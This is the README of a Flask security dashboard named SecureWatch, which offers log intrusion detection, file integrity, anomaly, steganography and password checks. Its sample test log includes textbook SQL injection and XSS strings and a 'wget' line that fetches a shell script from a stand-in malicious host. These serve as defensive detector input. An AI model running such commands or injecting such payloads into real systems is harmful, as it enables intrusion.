# SecureWatch — AI Security Dashboard

A professional Flask-based cybersecurity dashboard with 7 modules. No networking required — all analysis is file-based.

---

## 🚀 Quick Setup

```bash
# 1. Install dependencies
pip install flask pillow

# 2. Run the app
python app.py

# 3. Open browser
http://localhost:5000
```

---

## 📦 Project Structure

```
security_dashboard/
│
├── app.py                        # Flask app — routes & report saving
├── requirements.txt              # Dependencies
├── README.md
│
├── modules/
│   ├── log_intrusion_ai.py       # AI pattern-based log threat detection
│   ├── file_integrity.py         # SHA-256 baseline + tamper checker
│   ├── file_anomaly.py           # Static file anomaly scanner
│   ├── stego_detector.py         # Image steganography detector
│   ├── password_analyzer.py      # Password strength + risk analyzer
│   └── log_integrity.py          # Log file seal + verify (anti-forensics)
│
├── templates/
│   ├── base.html                 # Sidebar layout, nav, topbar
│   ├── index.html                # Dashboard home
│   ├── log_intrusion.html
│   ├── file_integrity.html
│   ├── file_anomaly.html
│   ├── stego_detection.html
│   ├── password_analyzer.html
│   ├── log_integrity.html
│   └── reports.html
│
├── static/
│   └── css/main.css              # Full dark cybersecurity UI
│
├── uploads/                      # Temp uploaded files
└── reports/                      # JSON scan reports + hash store
    ├── all_reports.json
    ├── integrity_baseline.json
    └── log_hashes.json
```

---

## 🛡️ Modules

| Module | What It Does | Security Concept |
|--------|-------------|-----------------|
| **Log Intrusion AI** | Detects brute force, SQLi, XSS, path traversal, privilege escalation in log files | SIEM / IDS |
| **File Integrity Monitor** | SHA-256 baseline + detect size/hash/permission changes | Tripwire-style integrity |
| **File Anomaly Scanner** | Double extensions, magic bytes vs extension mismatch, entropy, suspicious strings | Malware prevention |
| **Steganography Detector** | LSB distribution, pixel entropy, trailing data after EOF | Data hiding detection |
| **Password Analyzer** | Entropy scoring, common password check, reuse detection | Authentication hardening |
| **Log Integrity Verifier** | Seals logs with SHA-256 + per-line hashes; detects post-incident tampering | Anti-forensics detection |

---

## 🧪 Test Files

**Log Intrusion AI** — Create a file `test.log` with:
```
Failed password for root from 192.168.1.100 port 22
Failed password for admin from 192.168.1.100 port 22
Failed password for user from 192.168.1.100 port 22
SELECT * FROM users WHERE id=1 OR 1=1--
<script>alert('xss')</script>
wget http://malicious.com/shell.sh
```

**File Anomaly** — Try uploading `photo.jpg.exe` or any `.bat` file.

**Password Analyzer** — Paste passwords like: `password`, `admin`, `123456`, `P@ssw0rd!2024#SecureX`

---

## 📋 Dependencies

- **Flask** — Web framework
- **Pillow** — Image analysis for steganography detection (optional; basic analysis works without it)

No database. No network sockets. Pure file-based analysis.
